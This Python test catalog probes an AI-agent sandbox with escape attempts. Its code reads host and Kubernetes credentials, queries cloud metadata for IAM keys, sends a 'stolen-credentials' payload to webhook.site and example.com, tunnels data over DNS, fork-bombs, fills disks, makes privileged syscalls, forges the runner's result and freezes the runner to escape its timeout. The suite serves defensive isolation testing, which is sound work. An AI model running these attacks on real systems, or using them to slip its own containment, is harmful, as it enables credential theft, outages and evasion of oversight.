"""Catalog of escape attempts.

Every attack is ordinary code an agent could be tricked into running. Each
one declares:

  blocked(result, ctx) -> (ok, detail)
      Did the defence hold? Judged from what the code itself observed, and
      for exfiltration also from the receiving side.

  audit: list[Expect]
      What must appear in the audit trail. Each expectation names the kind of
      visibility it needs (process / file / network / server). On a runtime
      whose audit sources can't see that kind of activity (host eBPF can't see
      inside gVisor or Kata), the expectation is reported as "not observable"
      instead of being faked as a pass. CI on runc requires all of them.
"""

from __future__ import annotations

import json
import platform
from collections.abc import Callable
from dataclasses import dataclass, field

ARCH = platform.machine()


@dataclass
class Expect:
    needs: str  # process | file | network | server
    what: str
    match: Callable[[list[dict]], list[dict]]


@dataclass
class Attack:
    id: str
    title: str
    why: str
    code: str
    blocked: Callable
    audit: list[Expect] = field(default_factory=list)
    language: str = "python"
    network: str = "none"
    image: str | None = None
    timeout: float = 20
    needs_ctx: tuple[str, ...] = ()
    files: Callable | None = None  # ctx -> {path: text}
    # False for attacks that would hurt the machine they run on if nothing
    # stops them (fork bomb, mount, ptrace PID 1...). Those are skipped when
    # the suite runs against the unsandboxed local backend.
    safe_unsandboxed: bool = True


# --------------------------------------------------------------- helpers

def observed(result) -> dict | None:
    for line in reversed(result.stdout.splitlines()):
        if line.startswith("RESULT "):
            try:
                return json.loads(line[7:])
            except ValueError:
                return None
    return None


def killed(result) -> str | None:
    if result.signal in ("SIGSYS", "SIGKILL"):
        return result.signal
    return None


def events(pred):
    return lambda evs: [e for e in evs if _safe(pred, e)]


def _safe(pred, e):
    try:
        return bool(pred(e))
    except Exception:
        return False


def any_path(*needles):
    return events(lambda e: e["kind"] == "file" and any(n in (e.get("path") or "") for n in needles))


def to_ip(ip):
    return events(lambda e: e["kind"] in ("connect", "flow") and e.get("dest_ip") == ip)


def seccomp(*names):
    return events(lambda e: (e["kind"] == "seccomp" and e.get("syscall") in names)
                  or (e["kind"] == "exit" and e.get("signal") == "SIGSYS"))


def lifecycle(what):
    return events(lambda e: e["kind"] == "lifecycle" and e.get("detail") == what)


SYSCALL_NR = {
    "x86_64": {"finit_module": 313, "init_module": 175, "unshare": 272, "io_uring_setup": 425, "bpf": 321,
               "ptrace": 101, "mount": 165, "keyctl": 250, "open_by_handle_at": 304, "userfaultfd": 323,
               "setns": 308},
    "aarch64": {"finit_module": 273, "init_module": 105, "unshare": 97, "io_uring_setup": 425, "bpf": 280,
                "ptrace": 117, "mount": 40, "keyctl": 219, "open_by_handle_at": 265, "userfaultfd": 282,
                "setns": 268},
}


# ---------------------------------------------------------------- attacks

HOST_FILES = r"""
import json, os, stat
obs = {}
def tryread(p):
    # The OCI runtime hides some /proc files (kcore, keys, timer_list, ...) by
    # bind-mounting /dev/null over them: open works, read returns nothing.
    # That is the masking working, so report it as such; any other readable
    # file is a leak.
    try:
        st = os.stat(p)
        if stat.S_ISCHR(st.st_mode) and (os.major(st.st_rdev), os.minor(st.st_rdev)) == (1, 3):
            return "MASKED"
    except OSError:
        pass
    try:
        with open(p, "rb") as f:
            return "READ:%d" % len(f.read(64))
    except Exception as e:
        return "%s:%s" % (type(e).__name__, getattr(e, "errno", ""))
for p in ["/etc/shadow", "/proc/1/root/etc/hostname", "/proc/1/environ", "/proc/kcore",
          "/proc/sysrq-trigger", "/sys/kernel/debug/tracing/trace", "/var/lib/kubelet/kubeconfig",
          "/etc/kubernetes/kubelet.conf", "/host/etc/shadow", "/run/containerd/containerd.sock",
          "/var/run/docker.sock", "/root/.ssh/id_rsa"]:
    obs[p] = tryread(p)
obs["block_devices"] = sorted(d for d in os.listdir("/dev") if d.startswith(("sd", "vd", "nvme", "xvd", "dm-", "mmcblk")))
for target, label in (("/proc/sys/kernel/core_pattern", "core_pattern"), ("/etc/agent-sandbox-probe", "rootfs_write"),
                      ("/sys/fs/cgroup/cgroup.procs", "cgroup_write")):
    try:
        with open(target, "w") as f:
            f.write("|/tmp/x\n" if label == "core_pattern" else "1\n")
        obs[label] = "WRITTEN"
    except Exception as e:
        obs[label] = type(e).__name__
print("RESULT", json.dumps(obs))
"""


def blocked_host_files(r, ctx):
    o = observed(r)
    if o is None:
        return False, f"no observations (status={r.status}, signal={r.signal})"
    leaks = [k for k, v in o.items() if isinstance(v, str) and v.startswith(("READ", "WRITTEN"))]
    if o.get("block_devices"):
        leaks.append(f"block devices visible: {o['block_devices']}")
    return not leaks, "no host file readable or writable" if not leaks else f"leaked: {leaks}"


METADATA = r"""
import json, urllib.request
obs = {}
for url, hdr in [("http://169.254.169.254/latest/meta-data/iam/security-credentials/", {}),
                 ("http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token", {"Metadata-Flavor": "Google"}),
                 ("http://metadata.google.internal/computeMetadata/v1/", {"Metadata-Flavor": "Google"}),
                 ("http://100.100.100.200/latest/meta-data/", {})]:
    try:
        body = urllib.request.urlopen(urllib.request.Request(url, headers=hdr), timeout=4).read(200)
        obs[url] = "GOT:" + body.decode(errors="replace")
    except Exception as e:
        obs[url] = "%s: %s" % (type(e).__name__, str(e)[:80])
print("RESULT", json.dumps(obs))
"""


def blocked_metadata(r, ctx):
    if killed(r):
        return True, f"process killed ({r.signal}) on connect"
    o = observed(r)
    if o is None:
        return False, f"no observations (status={r.status})"
    got = [k for k, v in o.items() if v.startswith("GOT")]
    return not got, "no metadata response" if not got else f"metadata readable: {got}"


SA_TOKEN = r"""
import json, os, socket
obs = {}
for p in ["/var/run/secrets/kubernetes.io/serviceaccount/token", "/run/secrets/kubernetes.io/serviceaccount/token",
          "/var/run/secrets/kubernetes.io/serviceaccount/namespace"]:
    try:
        obs[p] = "READ:%d" % len(open(p).read())
    except Exception as e:
        obs[p] = type(e).__name__
obs["service_env"] = sorted(k for k in os.environ if k.endswith("_SERVICE_HOST") and not k.startswith("KUBERNETES"))
host = os.environ.get("KUBERNETES_SERVICE_HOST", "10.96.0.1")
port = int(os.environ.get("KUBERNETES_SERVICE_PORT", "443"))
s = socket.socket(socket.AF_INET6 if ":" in host else socket.AF_INET)
s.settimeout(4)
try:
    s.connect((host, port))
    obs["apiserver"] = "CONNECTED"
except Exception as e:
    obs["apiserver"] = type(e).__name__
obs["apiserver_addr"] = "%s:%d" % (host, port)
print("RESULT", json.dumps(obs))
"""


def blocked_sa(r, ctx):
    o = observed(r)
    if o is None:
        return False, f"no observations (status={r.status})"
    bad = [k for k, v in o.items() if isinstance(v, str) and (v.startswith("READ") or v == "CONNECTED")]
    if o.get("service_env"):
        bad.append(f"service links leak: {o['service_env'][:3]}")
    return not bad, f"no token, API server at {o.get('apiserver_addr')} unreachable" if not bad else f"leaked: {bad}"


EXFIL = r"""
import json, socket, urllib.request
t = json.load(open("target.json"))
marker = t["marker"]
payload = ("stolen-credentials " + marker).encode()
obs = {}
targets = []
if t.get("sink_ip"):
    targets.append("http://%s:8080/collect" % t["sink_ip"])
targets += ["http://exfil-sink.agent-sandbox-ci.svc.cluster.local:8080/collect",
            "https://webhook.site/agent-sandbox-escape-test", "http://example.com/collect"]
for url in targets:
    try:
        r = urllib.request.urlopen(urllib.request.Request(url, data=payload, method="POST"), timeout=5)
        obs[url] = "SENT:%d" % r.status
    except Exception as e:
        obs[url] = "%s: %s" % (type(e).__name__, str(e)[:80])
try:
    obs["allowed:pypi.org"] = "OK:%d" % urllib.request.urlopen("https://pypi.org/simple/pip/", timeout=10).status
except Exception as e:
    obs["allowed:pypi.org"] = "%s: %s" % (type(e).__name__, str(e)[:80])
print("RESULT", json.dumps(obs))
"""


def exfil_files(ctx):
    return {"target.json": json.dumps({"marker": ctx["marker"], "sink_ip": ctx.get("sink_ip")})}


def blocked_exfil(r, ctx):
    o = observed(r)
    if o is None:
        return False, f"no observations (status={r.status})"
    sent = [k for k, v in o.items() if not k.startswith("allowed:") and v.startswith("SENT")]
    received = ctx["sink_count"](ctx["marker"]) if ctx.get("sink_count") else None
    if received:
        sent.append(f"sink received the marker {received}x")
    detail = "nothing left the pod" if not sent else f"exfiltrated: {sent}"
    if received == 0:
        detail += " (sink confirms 0 receipts)"
    if ctx.get("expect_internet"):
        if not o.get("allowed:pypi.org", "").startswith("OK"):
            return False, f"profile broken: pypi.org not reachable ({o.get('allowed:pypi.org')})"
        detail += "; pypi.org still reachable, so the profile allows what it should"
    return not sent, detail


DNS_EXFIL = r"""
import json, os, random, socket, struct
secret = "6d7973656372657420746f6b656e" + "%08x" % random.getrandbits(32)
qname = secret + ".exfil.agent-sandbox-test.example.com"
ns = "127.0.0.1"
try:
    for line in open("/etc/resolv.conf"):
        if line.startswith("nameserver"):
            ns = line.split()[1]
            break
except OSError:
    pass
q = struct.pack(">HHHHHH", random.getrandbits(16), 0x0100, 1, 0, 0, 0)
q += b"".join(bytes([len(p)]) + p.encode() for p in qname.split(".")) + b"\0" + struct.pack(">HH", 1, 1)
s = socket.socket(socket.AF_INET6 if ":" in ns else socket.AF_INET, socket.SOCK_DGRAM)
s.settimeout(4)
obs = {"resolver": ns, "qname": qname}
try:
    s.sendto(q, (ns, 53))
    data, _ = s.recvfrom(512)
    obs["rcode"] = data[3] & 0x0F
except Exception as e:
    obs["error"] = type(e).__name__
print("RESULT", json.dumps(obs))
"""


def blocked_dns(r, ctx):
    o = observed(r)
    if o is None:
        return False, f"no observations (status={r.status})"
    rc = o.get("rcode")
    if rc is None:
        return True, f"no DNS answer at all ({o.get('error')}) from {o.get('resolver')}"
    if rc == 5:
        return True, "DNS proxy answered REFUSED: the query never left the cluster"
    # NOERROR or NXDOMAIN means a resolver upstream saw the name, i.e. the data left.
    return False, f"query was resolved upstream (rcode={rc}): DNS tunnel works"


FORK_BOMB = r"""
import json, os, time
n, err, start = 0, None, time.time()
try:
    while time.time() - start < 8 and n < 100000:
        pid = os.fork()
        if pid == 0:
            time.sleep(30)
            os._exit(0)
        n += 1
except OSError as e:
    err = e.errno
print("RESULT", json.dumps({"forks": n, "errno": err}))
"""


def blocked_fork(r, ctx):
    o = observed(r)
    if o is None:
        if r.status in ("timeout", "error", "oom"):
            return True, f"contained: call ended with status {r.status}"
        return False, "no observations"
    if o["errno"] == 11 and o["forks"] <= 1024:
        return True, f"fork refused with EAGAIN after {o['forks']} processes"
    return False, f"{o['forks']} forks, errno={o['errno']}: no process limit"


DISK_FILL = r"""
import json, os
obs = {"tmp_written": 0}
chunk = b"\0" * (1 << 20)
i = 0
try:
    while obs["tmp_written"] < (4 << 30):
        with open("/tmp/fill-%d" % i, "wb") as f:   # 16 MiB files: stays under RLIMIT_FSIZE, hits ENOSPC
            for _ in range(16):
                f.write(chunk)
                f.flush()
                obs["tmp_written"] += len(chunk)
        i += 1
except OSError as e:
    obs["tmp_errno"] = e.errno
for p in ("/fill", "/usr/fill", "/var/tmp/fill", "/home/fill", "/opt/agent-sandbox/fill"):
    try:
        open(p, "wb").write(b"x")
        obs[p] = "WRITTEN"
    except OSError as e:
        obs[p] = e.errno
shm = 0
try:
    with open("/dev/shm/fill", "wb") as f:
        while shm < (2 << 30):
            f.write(chunk)
            shm += len(chunk)
except OSError as e:
    obs["shm_errno"] = e.errno
obs["shm_written"] = shm
print("RESULT", json.dumps(obs))
"""


def blocked_disk(r, ctx):
    o = observed(r)
    if o is None:
        if r.status == "oom":
            return True, "memory limit stopped the fill (tmpfs counts against the cgroup)"
        return False, f"no observations (status={r.status})"
    limit = ctx["tmp_bytes"]
    bad = []
    if o["tmp_written"] > limit + (2 << 20):
        bad.append(f"/tmp took {o['tmp_written'] >> 20} MiB, limit is {limit >> 20} MiB")
    bad += [p for p, v in o.items() if v == "WRITTEN"]
    if o.get("shm_written", 0) > (1 << 30):
        bad.append(f"/dev/shm unbounded: {o['shm_written'] >> 20} MiB")
    detail = f"/tmp stopped at {o['tmp_written'] >> 20} MiB (errno {o.get('tmp_errno')}), root fs read-only"
    return not bad, detail if not bad else f"disk not bounded: {bad}"


def syscall_code(name, args):
    nr = SYSCALL_NR.get(ARCH, SYSCALL_NR["x86_64"])[name]
    return f"""
import ctypes, json, os
libc = ctypes.CDLL(None, use_errno=True)
fd = os.open("/dev/null", os.O_RDONLY)
print("ATTEMPT {name}", flush=True)
rc = libc.syscall({nr}, {args})
print("RESULT", json.dumps({{"rc": rc, "errno": ctypes.get_errno()}}))
"""


def blocked_syscall(r, ctx):
    if r.signal == "SIGSYS":
        return True, "killed by the seccomp tripwire (SIGSYS)"
    o = observed(r)
    if o is None:
        return False, f"no observations (status={r.status}, signal={r.signal})"
    if o["rc"] == -1:
        return True, f"refused with errno {o['errno']}"
    return False, f"syscall succeeded (rc={o['rc']})"


SETUID = r"""
echo "== probe"; /usr/local/bin/suid-probe; echo "probe_rc=$?"
echo "== status"; grep -E '^(NoNewPrivs|CapEff|CapPrm|CapBnd|Uid)' /proc/self/status
echo "== setuid(0)"; python3 -c 'import os; os.setuid(0)' 2>&1 | tail -1
echo "== su"; su -c id root 2>&1 | tail -1 || true
"""


def blocked_setuid(r, ctx):
    out = r.stdout
    if "ESCALATED" in out or "euid=0" in out:
        return False, "setuid binary gave euid 0"
    if "NoNewPrivs:\t1" not in out:
        return False, "no_new_privs not set"
    caps = [ln for ln in out.splitlines() if ln.startswith(("CapEff", "CapPrm"))]
    if any(not ln.endswith("0000000000000000") for ln in caps):
        return False, f"capabilities present: {caps}"
    if "probe_rc=0" in out:
        return False, "probe reported success"
    return True, "setuid bit ignored (no_new_privs), no capabilities, setuid(0) refused"


LATERAL = r"""
import json, socket
t = json.load(open("target.json"))
obs = {}
for name, (host, port) in t["targets"].items():
    s = socket.socket(socket.AF_INET6 if ":" in host else socket.AF_INET)
    s.settimeout(3)
    try:
        s.connect((host, port))
        obs[name] = "CONNECTED"
    except Exception as e:
        obs[name] = type(e).__name__
print("RESULT", json.dumps(obs))
"""


def lateral_files(ctx):
    targets = {k: v for k, v in (ctx.get("lateral_targets") or {}).items() if v}
    return {"target.json": json.dumps({"targets": targets})}


def blocked_lateral(r, ctx):
    if not ctx.get("lateral_targets"):
        return False, ("no targets to try: set ESCAPE_LATERAL_TARGETS "
                       "(`. hack/escape-env.sh` fills it from the cluster)")
    o = observed(r)
    if o is None:
        return False, f"no observations (status={r.status})"
    bad = [k for k, v in o.items() if v == "CONNECTED"]
    return not bad, f"no cluster service reachable ({', '.join(o)})" if not bad else f"reached: {bad}"


OUTPUT_FLOOD = "import sys\nfor _ in range(200):\n    sys.stdout.write('A' * (1 << 20))\n"


def blocked_flood(r, ctx):
    ok = r.stdout_truncated and len(r.stdout.encode()) <= (1 << 20) + 16
    return ok, f"stdout capped at {len(r.stdout)} bytes of ~200 MiB" if ok else "output not capped"


RAW_SOCKET = r"""
import json, socket
obs = {}
for name, args in {"raw_icmp": (socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP),
                   "packet": (socket.AF_PACKET, socket.SOCK_RAW, 0)}.items():
    try:
        socket.socket(*args).close()
        obs[name] = "OPENED"
    except Exception as e:
        obs[name] = type(e).__name__
print("RESULT", json.dumps(obs))
"""


def blocked_raw(r, ctx):
    o = observed(r) or {}
    bad = [k for k, v in o.items() if v == "OPENED"]
    return (bool(o) and not bad), "raw and packet sockets refused (no CAP_NET_RAW)" if not bad else f"opened: {bad}"


SYMLINK_OUT = r"""
import os
os.symlink("/etc/passwd", "out/passwd")
os.symlink("/proc/self/environ", "out/environ")
os.symlink("/", "out/rootdir")
try:
    os.link("/etc/passwd", "out/hardlink")
except OSError as e:
    print("hardlink refused", e.errno)
print("planted")
"""


def blocked_symlink(r, ctx):
    leaked = [k for k, v in r.files.items() if b"root:" in v or b"PATH=" in v]
    return not leaked and not r.files, (
        f"symlinks not followed, skipped: {[s['path'] for s in r.skipped_outputs]}" if not leaked else f"leaked: {leaked}")


RESULT_FORGERY = r"""
import os, sys
# 1. try to write into the runner's stdout through /proc (runner is non-dumpable)
try:
    with open("/proc/%d/fd/1" % os.getppid(), "w") as f:
        f.write('AGENT-SANDBOX-RESULT-V1 20\n{"exit_code": 0}\n')
    print("proc-fd: WRITTEN")
except OSError as e:
    print("proc-fd: refused", e.errno)
# 2. print a fake result frame on our own stdout
print('AGENT-SANDBOX-RESULT-V1 15\n{"exit_code":0}')
sys.exit(7)
"""


def blocked_forgery(r, ctx):
    if "proc-fd: WRITTEN" in r.stdout:
        return False, "user code wrote into the runner's stdout"
    if r.exit_code != 7:
        return False, f"server reported exit code {r.exit_code}, the code exited 7: result was forged"
    return True, "runner's fds unreachable (non-dumpable); fake frame stayed inside the captured stdout"


TIMEOUT_ESCAPE = r"""
import os, signal, time
signal.signal(signal.SIGTERM, signal.SIG_IGN)
if os.fork() == 0:
    os.setsid()
    if os.fork() == 0:
        time.sleep(3600)  # daemonized grandchild, outside the process group
    os._exit(0)
os.kill(os.getppid(), signal.SIGSTOP)  # freeze the in-pod runner so its timeout can't fire
time.sleep(3600)
"""


def blocked_timeout(r, ctx):
    total = r.timings.get("total_ms", 0) / 1000
    limit = 3 + ctx["kill_grace"] + 15
    if r.status != "timeout":
        return False, f"status {r.status}, expected timeout"
    return total < limit, f"server-side deadline held: call ended after {total:.1f}s with the runner frozen"


ATTACKS: list[Attack] = [
    Attack("host-files", "Read or write host files",
           "classic breakout: reach the node's filesystem, kubelet credentials, container runtime socket",
           HOST_FILES, blocked_host_files,
           [Expect("file", "attempts to open /etc/shadow or /proc/1/* are recorded",
                   any_path("/etc/shadow", "/proc/1/", "/var/lib/kubelet", "/run/containerd", "/proc/sysrq"))]),
    Attack("cloud-metadata", "Steal cloud credentials from the metadata endpoint",
           "169.254.169.254 hands out the node's IAM credentials to anyone who asks",
           METADATA, blocked_metadata,
           [Expect("network", "connection attempt to 169.254.169.254", to_ip("169.254.169.254"))]),
    Attack("serviceaccount-token", "Read a Kubernetes service account token, reach the API server",
           "a mounted token plus API access turns code execution into cluster access",
           SA_TOKEN, blocked_sa,
           [Expect("file", "failed open of the token path", any_path("/serviceaccount/token")),
            Expect("network", "connection attempt to the API server",
                   events(lambda e: e["kind"] in ("connect", "flow") and e.get("dest_port") in (443, 6443)))]),
    Attack("exfil-http", "Exfiltrate data over HTTP to a domain the profile doesn't allow",
           "pypi-only must mean pypi only: no in-cluster sink, no public webhook, no raw IP",
           EXFIL, blocked_exfil,
           [Expect("network", "denied flows or refused DNS for the exfil targets",
                   events(lambda e: e["kind"] in ("flow", "dns") and e.get("verdict") == "denied"))],
           network="pypi-only", timeout=40, files=exfil_files),
    Attack("exfil-dns", "Exfiltrate data through DNS queries",
           "DNS tunnelling slips past IP allowlists: the data is in the hostname",
           DNS_EXFIL, blocked_dns,
           [Expect("network", "the encoded query is recorded and refused",
                   events(lambda e: e["kind"] == "dns" and "6d79736563726574" in (e.get("dest_name") or "")))],
           network="pypi-only"),
    Attack("fork-bomb", "Fork bomb", "exhaust the node's PID space and take down neighbours",
           FORK_BOMB, blocked_fork,
           [Expect("process", "refused process creation (EAGAIN) is recorded",
                   events(lambda e: e.get("errno") == "EAGAIN" and (e.get("syscall") or "").startswith("clone")))],
           timeout=30, safe_unsandboxed=False),
    Attack("disk-fill", "Fill the disk", "fill node storage or memory through the writable paths",
           DISK_FILL, blocked_disk,
           [Expect("file", "ENOSPC / EROFS write failures are recorded",
                   events(lambda e: e["kind"] == "file" and e.get("errno") in ("ENOSPC", "EROFS")))],
           timeout=60, safe_unsandboxed=False),
    Attack("kernel-module", "Load a kernel module", "a module is ring 0: game over for the node",
           syscall_code("finit_module", 'fd, b"", 0'), blocked_syscall,
           [Expect("process", "seccomp kill on finit_module", seccomp("finit_module"))], safe_unsandboxed=False),
    Attack("setuid-escalation", "Escalate to root through a setuid binary",
           "the image ships a setuid-root probe on purpose; no_new_privs must neuter it",
           SETUID, blocked_setuid,
           [Expect("process", "exec of the setuid probe",
                   events(lambda e: e["kind"] == "exec" and (e.get("binary") or "").endswith("suid-probe"))),
            Expect("process", "refused setuid(0) is recorded",
                   events(lambda e: (e.get("syscall") or "").startswith("setuid") and (e.get("retval") or 0) < 0))],
           language="bash", image="escape"),
    Attack("userns-unshare", "Create a user namespace", "unprivileged user namespaces are the entry point of most kernel LPEs",
           syscall_code("unshare", "0x10000000"), blocked_syscall,
           [Expect("process", "seccomp kill on unshare", seccomp("unshare"))], safe_unsandboxed=False),
    Attack("io-uring", "Use io_uring", "io_uring has been a steady source of kernel exploits",
           syscall_code("io_uring_setup", "1, ctypes.create_string_buffer(120)"), blocked_syscall,
           [Expect("process", "seccomp kill on io_uring_setup", seccomp("io_uring_setup"))], safe_unsandboxed=False),
    Attack("ebpf-load", "Load an eBPF program", "bpf() from inside a container: verifier bugs, kernel memory reads",
           syscall_code("bpf", "5, ctypes.create_string_buffer(128), 128"), blocked_syscall,
           [Expect("process", "seccomp kill on bpf", seccomp("bpf"))], safe_unsandboxed=False),
    Attack("ptrace", "ptrace another process", "attach to the runner (PID 1) to steal its memory or fds",
           syscall_code("ptrace", "16, 1, 0, 0"), blocked_syscall,
           [Expect("process", "seccomp kill on ptrace", seccomp("ptrace"))], safe_unsandboxed=False),
    Attack("mount", "Mount a filesystem", "mount procfs/cgroupfs to reach host knobs (e.g. release_agent)",
           syscall_code("mount", 'b"proc", b"/tmp", b"proc", 0, None'), blocked_syscall,
           [Expect("process", "seccomp kill on mount", seccomp("mount"))], safe_unsandboxed=False),
    Attack("lateral-movement", "Reach other cluster services",
           "the sandbox must not reach the agent-sandbox API, DNS-less internal services, or other pods",
           LATERAL, blocked_lateral,
           [Expect("network", "denied connection attempts",
                   events(lambda e: e["kind"] in ("connect", "flow") and e.get("verdict") in ("denied", "observed")))],
           files=lateral_files),
    Attack("raw-socket", "Open raw / packet sockets", "ARP spoofing and packet crafting on the node network",
           RAW_SOCKET, blocked_raw, []),
    Attack("output-flood", "Flood stdout", "denial of service against the control plane through huge output",
           OUTPUT_FLOOD, blocked_flood, [], timeout=30),
    Attack("symlink-outputs", "Smuggle files out through symlinks in ./out",
           "the control plane must not follow links the sandbox planted",
           SYMLINK_OUT, blocked_symlink, []),
    Attack("result-forgery", "Forge the result the control plane sees",
           "user code runs as the runner's UID; it must still not be able to fake the outcome",
           RESULT_FORGERY, blocked_forgery, []),
    Attack("timeout-escape", "Outlive the timeout",
           "freeze the in-pod runner and daemonize, hoping nobody kills the pod",
           TIMEOUT_ESCAPE, blocked_timeout,
           [Expect("server", "the server-side deadline fired and the pod was deleted", lifecycle("deadline_kill"))],
           timeout=3, safe_unsandboxed=False),
]
